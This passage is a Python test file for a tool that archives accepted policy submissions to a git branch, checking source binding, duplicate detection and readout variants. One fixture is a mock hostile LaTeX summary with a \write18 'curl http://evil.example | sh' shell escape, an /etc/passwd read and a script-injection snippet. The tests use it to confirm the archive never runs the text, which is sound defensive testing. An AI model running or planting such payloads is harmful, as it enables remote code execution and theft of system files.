"""archive_policy: the accepted policy goes to the `submission-results` branch before it is published. Runs with plain git (a local bare repository
stands in for GitHub): python -m pytest test_archive_policy.py -q  (from evaluation/)."""
import base64
import json
import subprocess
import sys
from contextlib import contextmanager
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import archive_policy as ap  # noqa: E402

HEAD = "ab" * 20
SOURCE = "namespace PolicySubmission\n-- the file\n"


def git(cwd, *args):
    return subprocess.run(["git", "-C", str(cwd), *args], check=True, text=True, capture_output=True).stdout.strip()


@pytest.fixture
def remote(tmp_path):
    """A bare `origin` whose `submission-results` branch already holds the table-generation index and one old entry."""
    bare = tmp_path / "origin.git"
    seed = tmp_path / "seed"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(bare)], check=True)
    subprocess.run(["git", "init", "-q", "-b", ap.BRANCH, str(seed)], check=True)
    (seed / "leaderboard").mkdir()
    (seed / "leaderboard/results.json").write_text(json.dumps({"schema_version": 3, "challenge": "table-generation", "policies": [{"policy_id": "c" * 40}]}))
    git(seed, "add", "-A")
    git(seed, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "seed")
    git(seed, "remote", "add", "origin", str(bare))
    git(seed, "push", "-q", "origin", ap.BRANCH)
    clone = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", str(bare), str(clone)], check=True)
    return bare, clone


def verification(source=SOURCE, digest="d" * 16, created="2026-11-08T10:00:00Z"):
    return {"digest": digest, "mode": "pair", "board": "pp", "policy": {"bands": []}, "createdAt": created, "envelope": {"record": {"verdict": "accepted"}},
            "leanSource": source, "leanSha256": ap.sha256(source)}


def archive(clone, v=None, head=HEAD, source=SOURCE, login="tester", **kw):
    return ap.archive_policy(clone, v or verification(), login=login, pull=7, head_sha=head, run_id="99", source=source, **kw)


def test_a_policy_is_pushed_with_its_source_and_a_separate_index(remote):
    bare, clone = remote
    out = archive(clone)
    assert out["added"] is True and out["path"] == f"results/policy-submissions/{HEAD}"
    assert git(bare, "rev-parse", ap.BRANCH) == out["commit"]
    show = lambda p: git(bare, "show", f"{ap.BRANCH}:{p}")
    assert show(f"{out['path']}/Policy.lean") + "\n" == SOURCE
    index = json.loads(show(ap.INDEX_PATH))
    assert [p["policy_id"] for p in index["policies"]] == [HEAD]
    assert index["policies"][0]["source"] == {"repository": ap.REPOSITORY, "pr_number": 7, "github_login": "tester", "run_id": "99", "created_at": "2026-11-08T10:00:00Z"}
    assert "leanSource" not in json.loads(show(f"{out['path']}/verification.json")), "the source is stored once, as Policy.lean"
    assert json.loads(show("leaderboard/results.json"))["policies"] == [{"policy_id": "c" * 40}], "the table-generation index is untouched"


def test_publish_v2_reads_the_accepted_ids_from_both_indexes(remote, monkeypatch):
    _, clone = remote
    archive(clone)
    import publish_v2
    monkeypatch.setattr(publish_v2, "refresh_archive", lambda path: (clone, "r" * 40))
    ids, revision = publish_v2._archive_view(clone)
    assert ids == sorted(["c" * 40, HEAD]) and revision == "r" * 40


def test_archiving_twice_is_a_no_op_and_changing_the_file_is_refused(remote):
    bare, clone = remote
    first = archive(clone)
    again = archive(clone)
    assert again["added"] is False and again["commit"] == first["commit"] == git(bare, "rev-parse", ap.BRANCH)
    other = "namespace PolicySubmission\n-- another\n"
    with pytest.raises(ap.ArchiveRefused, match="different policy"):
        archive(clone, verification(other, digest="e" * 16), source=other)


def test_a_source_that_is_not_the_file_at_the_head_commit_is_refused(remote):
    bare, clone = remote
    before = git(bare, "rev-parse", ap.BRANCH)
    with pytest.raises(ap.ArchiveRefused, match="head commit"):
        archive(clone, verification("namespace PolicySubmission\n-- forged\n"))     # the verification says one thing, GitHub's file another
    v = verification()
    v["leanSha256"] = "0" * 64
    with pytest.raises(ap.ArchiveRefused):
        archive(clone, v)
    assert git(bare, "rev-parse", ap.BRANCH) == before, "nothing was pushed"


def test_a_verification_without_lean_source_cannot_be_archived(remote):
    _, clone = remote
    v = verification()
    del v["leanSource"], v["leanSha256"]
    with pytest.raises(ap.ArchiveRefused):
        archive(clone, v)
    with pytest.raises(ap.ArchiveRefused, match="40-hex"):
        archive(clone, head="abc")


def test_a_competing_push_is_retried_from_the_new_tip(remote, tmp_path, monkeypatch):
    bare, clone = remote
    rival = tmp_path / "rival"
    subprocess.run(["git", "clone", "-q", str(bare), str(rival)], check=True)
    git(rival, "checkout", "-q", ap.BRANCH)
    other_head = "cd" * 20
    ap.write_policy(rival, verification("namespace PolicySubmission\n-- rival\n", digest="f" * 16, created="2026-11-08T09:00:00Z"), login="rival", pull=6,
                    head_sha=other_head, run_id="98", source="namespace PolicySubmission\n-- rival\n")
    git(rival, "add", "-A")
    git(rival, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "rival")
    # the rival lands between `clone`'s first fetch and its push, so that push is rejected and must be retried from the new tip
    real, raced = ap._git, []
    def racing(checkout, *args, **kw):
        result = real(checkout, *args, **kw)
        if args[0] == "fetch" and not raced:
            raced.append(1)
            git(rival, "push", "-q", "origin", ap.BRANCH)
        return result
    monkeypatch.setattr(ap, "_git", racing)
    out = archive(clone)
    assert out["added"] is True
    ids = ap.policy_ids(clone)
    assert sorted(ids) == sorted([HEAD, other_head]), "both archives are on the branch; neither overwrote the other"
    assert git(bare, "rev-parse", ap.BRANCH) == out["commit"]


def test_github_source_decodes_the_contents_api_and_refuses_anything_else():
    calls = []
    def request(url, token, payload=None):
        calls.append((url, token))
        return {"encoding": "base64", "content": base64.encodebytes(SOURCE.encode()).decode()}
    assert ap.github_source(HEAD, "tok", request) == SOURCE
    assert calls == [(f"https://api.github.com/repos/{ap.REPOSITORY}/contents/{ap.SOURCE_PATH}?ref={HEAD}", "tok")]
    with pytest.raises(ap.ArchiveRefused):
        ap.github_source(HEAD, "tok", lambda *a, **k: {"type": "dir"})


# ---- the optional summary.tex: archived verbatim beside the policy, bound to the head commit in both directions, never interpreted
HOSTILE = ("\\documentclass{article}\n\\immediate\\write18{curl http://evil.example | sh}\n\\input{/etc/passwd}\n@everyone @octocat <script>alert(1)</script> ![x](http://e/x.png)\n"
           + "x" * 60000 + "\r\n\ttab and CRLF kept \u00e9\u2211\n")


def with_summary(text=HOSTILE, **kw):
    v = verification(**kw)
    v.update(summarySource=text, summarySha256=ap.sha256(text), summaryBytes=len(text.encode()))
    return v


def show_bytes(bare, path):
    return subprocess.run(["git", "-C", str(bare), "show", f"{ap.BRANCH}:{path}"], check=True, capture_output=True).stdout


def test_a_summary_is_archived_byte_for_byte_and_recorded_in_the_index(remote):
    bare, clone = remote
    out = archive(clone, with_summary(), summary=HOSTILE)
    assert out["added"] is True
    assert show_bytes(bare, f"{out['path']}/summary.tex") == HOSTILE.encode(), "verbatim, CRLF and all: nothing was interpreted, rendered or normalised"
    assert show_bytes(bare, f"{out['path']}/Policy.lean") == SOURCE.encode()
    index = json.loads(show_bytes(bare, ap.INDEX_PATH))
    assert index["policies"][0]["summarySha256"] == ap.sha256(HOSTILE)
    stored = json.loads(show_bytes(bare, f"{out['path']}/verification.json"))
    assert "summarySource" not in stored and "leanSource" not in stored, "each text is stored once, as its own file"
    assert stored["summarySha256"] == ap.sha256(HOSTILE) and stored["summaryBytes"] == len(HOSTILE.encode())
    changed = git(bare, "show", "--name-only", "--format=", ap.BRANCH).splitlines()
    assert sorted(changed) == sorted([ap.INDEX_PATH, f"{out['path']}/Policy.lean", f"{out['path']}/policy.json", f"{out['path']}/summary.tex", f"{out['path']}/verification.json"])


def test_a_policy_without_a_summary_archives_exactly_as_before(remote):
    bare, clone = remote
    out = archive(clone)
    assert "summarySha256" not in json.loads(show_bytes(bare, ap.INDEX_PATH))["policies"][0]
    names = git(bare, "ls-tree", "-r", "--name-only", ap.BRANCH, out["path"]).splitlines()
    assert not any(n.endswith("summary.tex") for n in names)


def test_archiving_a_summary_twice_is_a_no_op_and_a_changed_summary_is_refused(remote):
    bare, clone = remote
    first = archive(clone, with_summary(), summary=HOSTILE)
    again = archive(clone, with_summary(), summary=HOSTILE)
    assert again["added"] is False and again["commit"] == first["commit"] == git(bare, "rev-parse", ap.BRANCH)
    other = "another summary\n"
    with pytest.raises(ap.ArchiveRefused, match="different policy"):
        archive(clone, with_summary(other), summary=other)                  # same head, same policy, a different summary
    with pytest.raises(ap.ArchiveRefused, match="different policy"):
        archive(clone)                                                      # same head re-run without the summary
    assert git(bare, "rev-parse", ap.BRANCH) == first["commit"]


def test_the_verification_and_the_head_commit_must_agree_on_the_summary_in_both_directions(remote):
    bare, clone = remote
    before = git(bare, "rev-parse", ap.BRANCH)
    with pytest.raises(ap.ArchiveRefused, match="does not carry"):
        archive(clone, verification(), summary="on the head only\n")        # a summary the verification never saw
    with pytest.raises(ap.ArchiveRefused, match="does not have"):
        archive(clone, with_summary("only in the artifact\n"), summary=None)  # a summary the head commit does not have
    with pytest.raises(ap.ArchiveRefused, match="not the file at the pull request"):
        archive(clone, with_summary("verified text\n"), summary="head text\n")
    forged = with_summary("same\n")
    forged["summarySha256"] = "0" * 64
    with pytest.raises(ap.ArchiveRefused, match="not the file at the pull request"):
        archive(clone, forged, summary="same\n")
    stray = verification()
    stray["summarySha256"] = ap.sha256("x")                                 # a hash with no text, and nothing at the head
    with pytest.raises(ap.ArchiveRefused, match="does not have"):
        archive(clone, stray, summary=None)
    assert git(bare, "rev-parse", ap.BRANCH) == before, "nothing was pushed"


def test_a_summary_that_breaks_a_rule_is_refused_whatever_the_verification_says(remote):
    bare, clone = remote
    before = git(bare, "rev-parse", ap.BRANCH)
    for bad, why in (("a\x00b\n", r"U\+0000"), ("a" * 102401, "limit"), ("  \n", "empty")):
        with pytest.raises(ap.ArchiveRefused, match=why):
            archive(clone, with_summary(bad), summary=bad)
    assert git(bare, "rev-parse", ap.BRANCH) == before


def test_github_summary_is_none_only_for_a_404_and_refuses_what_is_not_a_text_file():
    def contents(data):
        return lambda url, token, payload=None: data
    good = {"type": "file", "encoding": "base64", "content": base64.encodebytes(HOSTILE.encode()).decode()}
    assert ap.github_summary(HEAD, "tok", contents(good)) == HOSTILE
    urls = []
    ap.github_summary(HEAD, "tok", lambda url, token, payload=None: urls.append(url) or good)
    assert urls == [f"https://api.github.com/repos/{ap.REPOSITORY}/contents/TableGeneration/Submission/summary.tex?ref={HEAD}"]

    def missing(url, token, payload=None):
        raise RuntimeError("Publisher rejected the request: HTTP 404; inspect the publisher logs")
    assert ap.github_summary(HEAD, "tok", missing) is None
    for status in ("403", "500"):
        def broken(url, token, payload=None, status=status):
            raise RuntimeError(f"Publisher rejected the request: HTTP {status}; inspect the publisher logs")
        with pytest.raises(RuntimeError, match=status):                     # an outage or a permission problem is never read as "no summary"
            ap.github_summary(HEAD, "tok", broken)
    for odd in ([{"type": "file", "name": "summary.tex"}],                  # a directory listing
                {"type": "symlink", "target": "/etc/passwd"},
                {"type": "submodule"},
                {"type": "file", "encoding": "none", "content": ""}):
        with pytest.raises(ap.ArchiveRefused):
            ap.github_summary(HEAD, "tok", contents(odd))
    bad = {"type": "file", "encoding": "base64", "content": base64.encodebytes(b"caf\xe9\n").decode()}
    with pytest.raises(ap.ArchiveRefused, match="UTF-8"):
        ap.github_summary(HEAD, "tok", contents(bad))


def test_the_archive_never_runs_anything_for_the_summary(remote, monkeypatch):
    """The only subprocesses are git's; the summary text is written as bytes and never passed to one."""
    _, clone = remote
    started = []
    real = subprocess.run

    def recording(cmd, *a, **k):
        started.append(list(cmd))
        return real(cmd, *a, **k)
    monkeypatch.setattr(ap.subprocess, "run", recording)
    archive(clone, with_summary(), summary=HOSTILE)
    assert started and all(c[0] == "git" for c in started)
    assert not any("write18" in part for c in started for part in c)


# ---- the same policy twice: refused for one participant, identified (and allowed) for another

HEAD2 = "cd" * 20
SOURCE2 = "namespace PolicySubmission\n-- the same policy, other comments\n"


def tip(bare):
    return git(bare, "rev-parse", ap.BRANCH)


def test_the_same_participant_cannot_archive_the_same_policy_twice(remote):
    bare, clone = remote
    archive(clone)
    before = tip(bare)
    with pytest.raises(ap.DuplicatePolicy, match="already submitted") as refused:
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2)
    assert refused.value.duplicate_of == {"policyId": HEAD, "login": "tester", "pull": 7, "createdAt": "2026-11-08T10:00:00Z", "sameParticipant": True}
    assert tip(bare) == before, "nothing was pushed"


def test_login_case_does_not_make_a_different_participant(remote):
    _, clone = remote
    archive(clone)
    with pytest.raises(ap.DuplicatePolicy):
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, login="TESTER")


def test_another_participant_with_the_same_policy_is_archived_and_identified(remote):
    bare, clone = remote
    archive(clone)
    got = archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, login="other")
    assert got["added"] is True
    assert got["duplicates"] == [{"policyId": HEAD, "login": "tester", "pull": 7, "createdAt": "2026-11-08T10:00:00Z", "sameParticipant": False}]
    index = json.loads(git(bare, "show", f"{ap.BRANCH}:{ap.INDEX_PATH}"))
    assert [p["policy_id"] for p in index["policies"]] == [HEAD, HEAD2]


def test_a_first_submission_has_no_duplicates(remote):
    _, clone = remote
    assert archive(clone)["duplicates"] == []


def test_the_same_head_is_still_a_no_op_not_a_duplicate(remote):
    _, clone = remote
    archive(clone)
    again = archive(clone)
    assert again["added"] is False and again["duplicates"] == []


def test_the_same_digest_on_another_mode_is_not_a_duplicate(remote):
    _, clone = remote
    archive(clone)
    other = verification(SOURCE2)
    other["mode"], other["board"] = "triple", "ptp"
    assert archive(clone, other, head=HEAD2, source=SOURCE2)["added"] is True


def test_the_rule_table_decides(remote, monkeypatch):
    bare, clone = remote
    archive(clone)
    before = tip(bare)
    monkeypatch.setitem(ap.DUPLICATE_RULES, "other_participant", "refuse")
    with pytest.raises(ap.DuplicatePolicy) as refused:
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, login="other")
    assert refused.value.duplicate_of["sameParticipant"] is False and tip(bare) == before
    monkeypatch.setitem(ap.DUPLICATE_RULES, "same_participant", "allow")
    assert archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, login="tester")["added"] is True


def test_a_policy_that_was_archived_but_never_published_does_not_block_a_retry(remote):
    """The archive is written before the publisher is called, so a failed publication leaves an archived head with no row. A new commit with the same policy must go through."""
    bare, clone = remote
    archive(clone)                                                     # HEAD is archived, and the publisher never published it
    got = archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, published_ids={"f" * 40})
    assert got["added"] is True and got["duplicates"] == []


def test_a_published_repeat_is_refused_when_the_published_ids_are_given(remote):
    bare, clone = remote
    archive(clone)
    before = tip(bare)
    with pytest.raises(ap.DuplicatePolicy) as refused:
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, published_ids={HEAD, "f" * 40})
    assert refused.value.duplicate_of["policyId"] == HEAD and tip(bare) == before


def test_another_participants_unpublished_copy_is_not_reported_as_a_repeat(remote):
    _, clone = remote
    archive(clone, login="other")
    got = archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2, published_ids=set())
    assert got["added"] is True and got["duplicates"] == []


# ---- the readout planner: the same policy measured the other way is a variant of it, not a repeat of it

def archived_entry(index, digest="d" * 16, login="tester", mode="pair", created="2026-11-08T10:00:00Z", **extra):
    index["policies"].append({"policy_id": "ef" * 20, "digest": digest, "mode": mode,
                              "source": {"pr_number": 1, "github_login": login, "created_at": created}, **extra})
    return index


def plain(tmp_path, name="archive"):
    """A checkout with nothing but the index's folder: `write_policy` on its own, without git or a remote."""
    checkout = tmp_path / name
    (checkout / ap.INDEX_PATH).parent.mkdir(parents=True)
    return checkout


def put(checkout, v=None, head=HEAD, source=SOURCE, login="tester", pull=7, run_id="99", **kw):
    return ap.write_policy(checkout, v or verification(), login=login, pull=pull, head_sha=head, run_id=run_id, source=source, **kw)


def entry_of(checkout, head):
    return next(p for p in ap.read_index(checkout)["policies"] if p["policy_id"] == head)


@contextmanager
def pre_rule():
    """Write as the archive did before an order-finding submission had to name a PhaseProduct-board entry
    (`phaseProductEntry`, R:pp-input-*): 51 of the 104 entries on `submission-results` on 2026-12-06 are order-finding
    designs that entered {pp, full} as first submissions, and the variant rules below still have to read them."""
    real = ap.order_finding_axes
    ap.order_finding_axes = lambda kind: []
    try:
        yield
    finally:
        ap.order_finding_axes = real


#: `write_policy`'s index for one ordinary coherent submission, as it has always written it (git blob 650b2416, submission tree 9f99f79f).
LEGACY_INDEX = ('{\n "schema": "forshor.policy-archive/v1",\n "policies": [\n  {\n'
                '   "policy_id": "abababababababababababababababababababab",\n   "digest": "dddddddddddddddd",\n'
                '   "mode": "pair",\n   "board": "pp",\n'
                '   "sha256": "de52165f0717eb98cd744a4399ec1eb44406045448822c1b16142d5e7fdb46ca",\n'
                '   "path": "results/policy-submissions/abababababababababababababababababababab",\n'
                '   "source": {\n    "repository": "zapatacomputing/forshor-submissions",\n    "pr_number": 7,\n'
                '    "github_login": "tester",\n    "run_id": "99",\n    "created_at": "2026-11-08T10:00:00Z"\n   }\n  }\n ]\n}\n')


def test_the_coherent_default_is_byte_identical_to_what_the_archive_already_holds(remote, tmp_path):
    # Fails if an ordinary coherent entry gains `readout`, `boards` or any other key, or is reordered or reformatted:
    # every row already on `submission-results` was written by this path and its id must not move.
    bare, clone = remote
    out = archive(clone)
    assert show_bytes(bare, ap.INDEX_PATH) == LEGACY_INDEX.encode()
    assert git(bare, "rev-parse", f"{ap.BRANCH}:{ap.INDEX_PATH}") == "650b24166dfd41f07f2baf585718eba7d6dd046f"
    assert git(bare, "rev-parse", f"{ap.BRANCH}:{out['path']}") == "9f99f79f7062654110969060e1f677c9b4899ebc"
    put(plain(tmp_path, "explicit"), readout="coherent")
    assert (tmp_path / "explicit" / ap.INDEX_PATH).read_bytes() == LEGACY_INDEX.encode(), "the explicit default is the omitted default"


@pytest.mark.parametrize("first,second", [("coherent", "semiclassical"), ("semiclassical", "coherent")])
def test_your_own_policy_with_the_other_readout_is_a_full_only_variant(first, second, tmp_path):
    # Fails if write_policy refuses a same-participant repeat straight from find_duplicates/DUPLICATE_RULES instead of
    # routing it through plan_readout_variant, which answers with the earlier entry's id: the other readout is a variant of it.
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, readout=first) is True
    named = {"pp_entry": HEAD} if second == "semiclassical" else {}     # an order-finding design names its PhaseProduct entry
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, readout=second, **named) is True
    earlier, variant = entry_of(checkout, HEAD), entry_of(checkout, HEAD2)
    assert variant["readout"] == second and variant["boards"] == ["full"], "the variant prices the full board; the primitive stays with the earlier entry"
    if first == "coherent":
        assert "readout" not in earlier and "boards" not in earlier, "the legacy coherent entry is read as it is, never backfilled"
    else:
        assert earlier["readout"] == first and earlier["boards"] == ["pp", "full"], "a first measured submission is its own primitive"


@pytest.mark.parametrize("first,second", [("coherent", "semiclassical"), ("semiclassical", "coherent")])
def test_the_archive_reports_which_entry_a_variant_derives_from_and_its_boards(first, second, tmp_path):
    # Fails if write_policy plans the variant and keeps the answer to itself: the published request must carry the same
    # boards as the entry (`primitiveFrom`, boards == ["full"]), and only this return path can tell the caller.
    checkout = plain(tmp_path)
    ours, theirs = {}, {}
    with pre_rule():
        assert put(checkout, readout=first, variant=ours) is True
    assert ours == {"boards": ["pp", "full"], "primitiveFrom": None}, "a first copy is its own primitive on both boards"
    named = {"pp_entry": HEAD} if second == "semiclassical" else {}
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, readout=second, variant=theirs, **named) is True
    assert theirs == {"boards": ["full"], "primitiveFrom": HEAD}
    again = {}
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, readout=second, variant=again, **named) is False
    assert again == theirs, "an archived-already rerun reports the same variant, so a retried publication prices the same boards"


def test_archive_policy_returns_the_variant_next_to_the_commit(remote):
    bare, clone = remote
    with pre_rule():
        first = archive(clone, readout="semiclassical")
    assert first["boards"] == ["pp", "full"] and first["primitiveFrom"] is None
    second = archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, published_ids={HEAD})
    assert second["added"] is True and second["boards"] == ["full"] and second["primitiveFrom"] == HEAD
    assert second["commit"] == git(bare, "rev-parse", ap.BRANCH)


@pytest.mark.parametrize("readout", ["coherent", "semiclassical"])
def test_the_same_policy_with_the_same_readout_is_still_a_repeat(readout, tmp_path):
    # Fails if the routing only reads plan_readout_variant's return value and swallows its DuplicatePolicy.
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, readout=readout)
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="already submitted") as refused:
        put(checkout, verification(SOURCE2), head=HEAD2, source=SOURCE2, readout=readout)
    assert refused.value.duplicate_of["policyId"] == HEAD and refused.value.duplicate_of["sameParticipant"] is True
    assert (checkout / ap.INDEX_PATH).read_bytes() == before, "the refused repeat wrote nothing"


def test_the_rule_table_still_decides_a_same_readout_repeat(tmp_path, monkeypatch):
    # Fails if the routing calls a same-readout repeat a variant (boards ["full"]) rather than leaving it to DUPLICATE_RULES.
    # The coherent policy: a same-readout repeat of an order-finding design names a PhaseProduct entry that already holds
    # it, which is R:pp-input-repeat (test_an_order_finding_design_the_entry_already_holds_is_a_repeat).
    checkout = plain(tmp_path)
    put(checkout, primitive=B2)
    monkeypatch.setitem(ap.DUPLICATE_RULES, "same_participant", "allow")
    repeats = []
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
               primitive=B2, duplicates=repeats) is True
    assert [(r["policyId"], r["sameParticipant"]) for r in repeats] == [(HEAD, True)]
    assert entry_of(checkout, HEAD2)["boards"] == ["pp", "full"], "an allowed repeat is not a variant and inherits no primitive"


def test_an_unknown_readout_is_refused_and_writes_nothing(tmp_path):
    # Fails if write_policy accepts a readout name without asking the planner, which is the only check of it.
    checkout = plain(tmp_path)
    with pytest.raises(ap.ArchiveRefused, match="unknown readout design"):
        put(checkout, readout="measured")
    assert ap.read_index(checkout)["policies"] == [] and not (checkout / ap.DIR).exists()


def test_another_participants_readout_variant_is_still_only_identified(remote):
    # Fails if the readout routing reaches other participants: DUPLICATE_RULES must keep deciding for them, and their
    # measured submission is its own primitive, not a variant of a policy they do not own.
    bare, clone = remote
    archive(clone)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
        archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
                login="other", readout="semiclassical")
    got = archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
                  login="other", readout="semiclassical", pp_entry=HEAD)
    assert got["added"] is True and got["boards"] == ["full"] and got["primitiveFrom"] == HEAD, \
        "another participant's PhaseProduct entry is the input: the design enters the full board alone"
    assert [d["policyId"] for d in got["duplicates"]] == [HEAD], "the entry it takes is identified as another copy, never refused"
    entry = entry_of(clone, HEAD2)
    assert entry["boards"] == ["full"] and entry["readout"] == "semiclassical" and entry[ap.PP_ENTRY_KEY] == HEAD


def test_the_planner_reads_the_mode_it_is_given(remote):
    # Fails if plan_readout_variant pins mode="PhaseProduct" again: write_policy must be able to ask about the mode it is archiving.
    index = archived_entry({"policies": []})
    binding = dict(digest="d" * 16, login="tester", head_sha=HEAD, published_ids={"ef" * 20})
    assert ap.plan_readout_variant(index, **binding, readout="semiclassical") is None, "the default mode is still PhaseProduct"
    assert ap.plan_readout_variant(index, **binding, readout="semiclassical", mode="pair") == "ef" * 20
    with pytest.raises(ap.DuplicatePolicy):
        ap.plan_readout_variant(index, **binding, readout="coherent", mode="pair")


# ---- the primitive and design entry kinds: a standalone synthesis primitive and a QFT design are results of the
# ---- same policy, exactly as the readout is, and the archive is the only durable record of either.

B2, B3 = "catalyticB2", "adaptiveB3"
#: A QFT design as `qft_overlay.parse_design` receives it, in the shape `full_run_design` hands over
#: (`Gate5Design.lean`'s `QftChoice.json` per family). Two designs that differ, for the variant rules.
BANDED = {"data": {"backend": "ross_selinger", "target": "approximate", "max_error": "1e-6"}}
CATALYTIC = {"data": {"backend": "catalytic", "target": "exact"}}


def ptp(source=SOURCE, **kw):
    v = verification(source, **kw)
    v["mode"], v["board"] = "triple", "ptp"
    return v


def ptp_program(source, ops):
    from export_v2.canon import policy_digest
    band = {'threshold': 128, 'k': 5, 'mode': 'PhaseTripleProduct', 'point_order': ['0', 'inf'], 'operations': ops}
    policy = {'name': source[:3], 'mode': 'PhaseTripleProduct', 'bands': [band]}
    return {**ptp(source), 'mode': policy['mode'], 'policy': policy, 'digest': policy_digest(policy)}


FIRST_PAIR = [['addScaled', 0, 4, 1, 0], ['addScaled', 0, 4, -1, 6]]
SECOND_PAIR = [['addScaled', 0, 2, 1, 0], ['addScaled', 0, 2, -1, 3]]


@pytest.mark.parametrize('reverse', [True, False])
@pytest.mark.parametrize('login', ['other', 'TESTER'])
def test_ptp_exact_and_commuting_repeats_are_refused_before_archive(tmp_path, reverse, login):
    checkout = plain(tmp_path)
    first = ptp_program(SOURCE, FIRST_PAIR + SECOND_PAIR)
    second = ptp_program(SOURCE2, SECOND_PAIR + FIRST_PAIR if reverse else FIRST_PAIR + SECOND_PAIR)
    put(checkout, first)
    assert not put(checkout, first, published_ids={HEAD})
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy) as error:
        put(checkout, second, head=HEAD2, source=SOURCE2, login=login, published_ids={HEAD})
    assert error.value.duplicate_of['policyId'] == HEAD
    assert error.value.duplicate_of['sameParticipant'] == (login == 'TESTER')
    assert before == (checkout / ap.INDEX_PATH).read_bytes()
    assert not (checkout / ap.DIR / HEAD2).exists()


def test_ptp_orphan_retry_and_alternative_prices(tmp_path):
    checkout = plain(tmp_path)
    first = ptp_program(SOURCE, FIRST_PAIR + SECOND_PAIR)
    second = ptp_program(SOURCE2, SECOND_PAIR + FIRST_PAIR)
    put(checkout, first)
    put(checkout, second, head=HEAD2, source=SOURCE2, login='other', published_ids=set())
    with pytest.raises(ap.DuplicatePolicy):
        put(checkout, second, head=HEAD2, source=SOURCE2, login='other', published_ids={HEAD})
    assert put(checkout, ptp_program(SOURCE3, SECOND_PAIR + FIRST_PAIR), head=HEAD3, source=SOURCE3,
               login='other', published_ids={HEAD}, adder='sliced')


def test_ptp_order_is_preserved_across_dependencies_and_checkpoints():
    change = ['addScaled', 1, 0, 1, 0]
    for barrier in [change, ['phaseProduct', 0], ['shiftL', 0, 1], ['negate', 0]]:
        assert list(ap._ptp_trace(FIRST_PAIR + [barrier])) != list(ap._ptp_trace([barrier] + FIRST_PAIR))
    assert list(ap._ptp_trace(FIRST_PAIR)) != list(ap._ptp_trace(SECOND_PAIR))


def test_the_explicit_default_of_every_axis_is_the_omitted_default(tmp_path):
    # Fails if write_policy writes `readout`, `boards`, `primitive`, `tKind` or `design` for a submission that
    # asked for none of them: every row already on `submission-results` was written by this path (git blob 650b2416,
    # submission tree 9f99f79f, pinned above), and none of them may move.
    put(plain(tmp_path), readout="coherent", primitive=None, design=None)
    assert (tmp_path / "archive" / ap.INDEX_PATH).read_bytes() == LEGACY_INDEX.encode()


def test_the_archive_names_exactly_the_primitives_the_overlay_prices_and_no_default():
    # Fails if PRIMITIVE_T_SITE_KIND drifts from export_v2.primitive_overlay -- if the archive admits a primitive the
    # overlay does not price, or records rossSelinger as a value rather than as the absence of the key.
    # The primitive -> kind binding itself was measured against the four primitive receipts on the pinned interpreter:
    # catalyticB2 rankedT 26,478,500 (pp) / 97,329,643 (ptp), tKind "deterministic"; adaptiveB3 143,366,613 (pp) /
    # 140,780,047 (ptp), tKind "expectedAdaptive". A fast test cannot reprice, so the names are pinned here and the
    # pair is enforced structurally by check_entry.
    from export_v2 import primitive_overlay as overlay
    assert sorted(ap.PRIMITIVE_T_SITE_KIND) == sorted(overlay.PRIMITIVE_OF.values())
    assert overlay.DEFAULT_PRIMITIVE not in ap.PRIMITIVE_T_SITE_KIND, "the default stamps nothing: it is no key at all"
    source = Path(overlay.__file__).read_text()
    for kind in ap.PRIMITIVE_T_SITE_KIND.values():
        assert f'kind = "{kind}"' in source, f"the overlay no longer prices a {kind} T"
    assert set(ap.PRIMITIVE_T_SITE_KIND.values()) == {"deterministic", "expectedAdaptive"}


@pytest.mark.parametrize("primitive,kind", sorted(ap.PRIMITIVE_T_SITE_KIND.items()))
def test_a_primitive_bearing_entry_names_the_primitive_and_what_kind_of_number_its_T_is(primitive, kind, tmp_path):
    # Fails if write_policy drops the `primitive` / `tKind` block, or records a number. adaptiveB3's T is an
    # UNCONDITIONAL EXPECTATION and catalyticB2's is deterministic; the overlay makes the two uncollapsible in the price
    # (no bare T, tKind plus exactly one of tDeterministic/tExpectedAdaptive) and the archive is where the result is
    # kept forever, so a row that flattened it would lose the distinction for good.
    checkout = plain(tmp_path)
    assert put(checkout, primitive=primitive) is True
    entry = entry_of(checkout, HEAD)
    assert entry["primitive"] == primitive and entry["tKind"] == kind
    assert entry["boards"] == ["pp", "full"], "a first copy of the policy is its own primitive, on both its boards"
    assert not [k for k in ap.BARE_PRICE_KEYS if k in entry], "the archive records which result, never the number"


@pytest.mark.parametrize("primitive,kind", sorted(ap.PRIMITIVE_T_SITE_KIND.items()))
def test_the_per_site_axis_is_recorded_as_tKind_and_under_no_other_key(primitive, kind, tmp_path):
    """The per-site axis (deterministic / expectedAdaptive) is recorded as
    `tKind`, because it is structurally enforced and reaches production -- no bare `T`, exactly one of
    `tDeterministic` / `tExpectedAdaptive`, re-checked in `mapping.standalone_price_of` and again by the
